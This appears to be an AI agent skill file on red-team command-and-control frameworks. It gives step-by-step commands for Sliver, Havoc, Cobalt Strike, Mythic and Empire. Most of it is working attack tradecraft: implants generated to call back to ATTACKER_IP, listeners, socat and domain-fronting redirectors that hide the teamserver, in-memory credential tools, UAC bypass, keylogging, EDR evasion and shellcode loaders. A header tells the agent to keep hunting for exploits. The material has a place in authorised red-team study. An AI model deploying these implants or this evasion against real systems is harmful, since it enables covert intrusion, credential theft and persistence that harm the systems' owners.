---
name: c2-frameworks
description: Command-and-control (C2) frameworks for red-team and post-exploitation. Covers Sliver (Go implants, mTLS/WG/HTTP, sessions, beacons), Havoc (C/C++ implants, Python teamserver, GUI), Cobalt Strike (teamserver, beacons, Malleable C2, aggressor), Mythic (modular docker-based, payload types + C2 profiles), PowerShell Empire/Starkiller, and lightweight options (Merlin, Villain, netcat listeners). Includes listener-vs-beacon-vs-implant terminology, redirector architecture (domain fronting, CDN, socat redirectors), sleep/jitter opsec, payload generation patterns, and a framework-selection matrix by target constraints (file size, language, EDR presence, egress). Use when setting up a C2 for an engagement, generating staged/stageless implants, configuring redirectors, or choosing the right framework for a constrained target.
sources: sliver_docs, havoc_docs, cobalt_strike_manual, mythic_docs, rasta_mouse_c2, red_team_ops
report_count: 25
---

> Before concluding a path is impossible, search first: web search, writeups, PoC/exploit repos, CVE/NVD, vendor docs — and your own knowledge of the technology. Record what you searched and what you found; only then may a hypothesis be deferred or killed.

## Crown Jewel Targets

A C2 is your engagement's backbone. Pick by target constraints:

- **Stealthy long-term red team** — Sliver/Cobalt Strike with redirectors + Malleable C2 (blend with legit traffic)
- **EDR-heavy environment** — Havoc (sleep-mask, syscall implants) or custom BOFs over Sliver
- **Quick lab / CTF / small fleet** — Empire or Villain (fast setup, PowerShell-focused)
- **Modular multi-payload** — Mythic (generate .NET/Go/JScript/etc. from one config, multiple C2 transports)
- **Air-gapped / weird egress** — Mythic with a custom C2 profile (DNS, ICMP, SMB pipe)

## Terminology (so configs make sense)

| Term | Meaning |
|---|---|
| **Listener** | the server-side endpoint receiving callbacks (HTTP/HTTPS/mTLS/WG/DNS/SMB) |
| **Implant / agent / beacon** | the code running on the victim that calls back |
| **Session** | an interactive, persistent connection (mTLS/WG) — low latency |
| **Beacon** | an asynchronous callback (HTTP/DNS) — sleeps, checks in, runs tasks (stealthier) |
| **Stager** | a tiny first-stage that downloads the full implant (smaller footprint, more risk) |
| **Stageless** | the full implant in one binary (bigger, no second fetch) |
| **Redirector** | a middlebox (socat/nginx/CDN) that forwards victim→teamserver, hiding the teamserver IP |
| **Malleable C2** | customizable network/profile (URIs, headers, jitter, data encoding) to mimic legit traffic |
| **BOF** | Beacon Object File — in-process C plugin (runs in beacon memory, no child process) |

## Framework-selection matrix

| Need | Best choice | Why |
|---|---|---|
| EDR evasion, syscalls, sleep-mask | **Havoc** | C implants, indirect syscalls, sleep obfuscation |
| Free, mature, mTLS/WG, cross-platform | **Sliver** | Go, strong crypto, no license |
| Enterprise red team, Malleable C2, BOFs | **Cobalt Strike** | gold standard, aggressor scripting (paid) |
| Multi-payload, multi-transport, modular | **Mythic** | docker, swappable payload+transports |
| PowerShell tradecraft, quick wins | **Empire** | PS history, Starkiller GUI |
| SMB/named-pipe C2 (air-gapped pivot) | **Cobalt Strike / Sliver** | SMB beacon for lateral |
| DNS egress only | **Mythic (DNS profile) / dnscat2** | tunnel over DNS queries |

## Sliver (free, Go, mTLS/WG/HTTP)

```bash
# Install + start teamserver:
curl -fsSL https://sliver.sh/install | bash
sliver                                                          # starts the server (repl)

# Generate an implant (stageless, mTLS, cross-compile):
sliver > generate --mtls ATTACKER_IP:443 --os windows --arch amd64 --save ./implants
# HTTP beacon (sleeps, stealthier):
sliver > generate --http ATTACKER_IP:80 --os windows --save ./implants --skip-symbols
# WireGuard (fast encrypted session):
sliver > generate --wg ATTACKER_IP:53 --os windows --save ./implants

# Start a listener:
sliver > mtls -L 0.0.0.0 -l 443                  # mTLS listener
sliver > http -L 0.0.0.0 -l 80                    # HTTP listener
# WireGuard: the server auto-listens on the WG port you specify at generate-time
#   (generate --wg ATTACKER:53); use 'wg-config' to generate the WG client config.

# Once an implant calls back:
sliver > sessions                                  # list
sliver > use <session-id>                          # interact
sliver (implant) > shell                           # pop a shell
sliver (implant) > execute-assembly Rubeus.exe dump # run .NET in memory
sliver (implant) > upload/download
```
- Implants auto-reconnect; sessions are persistent (mTLS/WG), beacons async (HTTP).
- `--debug` for troubleshooting; `settings` to tweak.

## Havoc (free, C/C++ implants, GUI)

```bash
# Build (needs nim + mingw):
git clone https://github.com/HavocFramework/Havoc.git ; cd Havoc
make                                              # builds teamserver + client
./teamserver teamserver IP --listen-port 40056 --debug
./havoc                                           # GUI client connects to teamserver

# In the GUI:
#  View > Listeners > Add (HTTP/HTTPS/SMB), set Host/User-Agent/headers (malleable).
#  Payloads > Generate: pick Sleep, Jitter, Syscalls (Indirect/Direct), Sleep Mask (on/off),
#    injection techniques (spawn/spawnless), arch x64/x86, output EXE/DLL/Shellcode.
#  Agents tab: interact, run modules, BOFs, screenshot, keylog.
```
- **Sleep mask** XORs implant memory while sleeping (evades memory scanners).
- **Indirect syscalls** + **spawn-to** (PPID spoofing) for EDR evasion.

## Cobalt Strike (paid, enterprise standard)

```bash
# Start teamserver (sets the teamserver password + Malleable C2 profile + kill date):
./teamserver TEAMSERVER_IP PASSWORD profile.profile 20181231
# Client:
./cobaltstrike                    # connect, set listener, generate beacon

# Listeners: Payloads > Listeners > Add (HTTP/HTTPS/DNS/SMB/TCP).
# Generate beacon: Payloads > Windows Executable (stageless) / Staged (smaller).
# Malleable C2 profile (mimics legit HTTP — e.g. jQuery/AWS):
#   set uri "/jquery-3.4.1.min.js";
#   http-get { client { ... } server { ... } }    # customize get/post stages
#   set sleeptime 60000; set jitter 20;
# In a beacon:
beacon> help
beacon> shell whoami
beacon> execute-assembly Seatbelt.exe -group=all
beacon> runasadmin                                # BypassUAC techniques
beacon> connect / link                            # SMB beacon chaining for pivoting
# Aggressor scripts (.cna): automate tasks, hook events, extend the UI.
```
- **BOFs** (`inline-execute`): run C code in the beacon process (no child proc, low log noise).
- **Beacon chaining**: SMB beacon on internal host links to HTTP beacon on edge (pivot).

## Mythic (free, modular, docker)

```bash
# Install (docker + docker-compose):
git clone https://github.com/its-a-feature/Mythic.git ; cd Mythic
sudo ./install_docker_ubuntu.sh
# Add a payload type (e.g. apollo for .NET, apollo/poseidon for Go) and a C2 profile:
sudo ./mythic-cli install github https://github.com/MythicAgents/apollo
sudo ./mythic-cli install github https://github.com/MythicC2Profiles/http
sudo ./mythic-cli start                            # builds + starts containers

# Web UI (https://127.0.0.1:7443): create a payload (pick agent, C2 profile, options),
#   download the binary, deploy on victim. Callbacks appear in the "Callbacks"/"Tasks" view.
```
- Each **payload type** (apollo, poseidon, merlin, athena...) is a separate container.
- Each **C2 profile** (http, discord, slack, tcp, smb) is swappable independently.
- Best for: generating many payload formats (exe/dll/shellcode/jscript) from one config.

## Empire / Starkiller (PowerShell-first, free)

```bash
# Empire 4+ (python):
git clone https://github.com/BC-SECURITY/Empire.git ; cd Empire
./ps-empire server                                 # teamserver
./ps-empire client                                 # CLI (or use Starkiller GUI)

# In the client:
(Empire) > listeners
(Empire: listeners) > uselistener http            # set Host/Port
(Empire: listeners/http) > execute
(Empire) > usestager windows/launcher_bat         # generate a stager
(Empire) > agents                                   # interact with called-back agents
```
Strong for PowerShell/C# tradecraft; weaker on EDR evasion than Havoc.

## Redirector architecture (hide the teamserver)

```
victim -> redirector (CDN/socat/nginx) -> teamserver
```
```bash
# socat redirector (cheap VPS):
socat TCP-LISTEN:443,fork,reuseaddr TCP:TEAMSERVER:443
# nginx reverse proxy with SNI routing (multiple beacons per IP):
#   stream { server { listen 443; ssl_preread on; ... proxy_pass teamserver; } }
# Domain fronting: beacon connects to a trusted CDN front (e.g. cloudfront) whose
#   Host header routes to your redirector — hides teamserver IP entirely.
# DNS redirector: forward a subdomain's queries to a dnscat2/Mythic DNS listener.
```
- Teamserver IP never touches the victim directly.
- Rotate redirectors per engagement; burn one, keep the teamserver.

## Sleep / jitter / timing opsec

| Setting | Effect |
|---|---|
| Low sleep (1-5s) | responsive, NOISY (frequent callbacks) |
| High sleep (60-300s) | stealthy, slow ops |
| Jitter (10-30%) | randomized interval — evades time-based detection |
| Working hours | beacon only active 9-5 (blends with user) |
| Kill date | beacon self-destructs after engagement end |

Default to **60s sleep + 20% jitter** for red-team; 1-5s for lab/CTF speed.

## Payload generation patterns

```bash
# Stageless (full implant, bigger, no second-stage fetch — safer if egress is filtered):
sliver > generate --mtls ATTACKER:443 --save ./
# Staged (tiny stager downloads full — smaller, but the fetch is a detection point):
# (Cobalt Strike: Payloads > Staged; Sliver: use stager shells via donut/etc.)
# Shellcode output (inject into a process / loader):
sliver > generate --mtls ATTACKER:443 --format shellcode --save ./sc.bin
# Wrap shellcode in a custom loader (C) for evasion:
#   VirtualAlloc -> memcpy -> CreateThread on sc.bin
# DLL / service exe for persistence:
sliver > generate --mtls ATTACKER:443 --format shared-lib --save ./implant.dll
```

## Validate

1. Implant calls back to the teamserver (session/beacon appears) through the redirector.
2. Channel blends with allowed egress (right port, legit-looking HTTP, no blocked protocols).
3. Sleep/jitter set appropriately (not 1s in a stealth engagement).
4. Teamserver IP is never directly visible to the victim (redirector in front).
5. Kill date set (no beacons survive past engagement end).
6. Tested the full chain: generate → deploy → callback → execute command → egress.
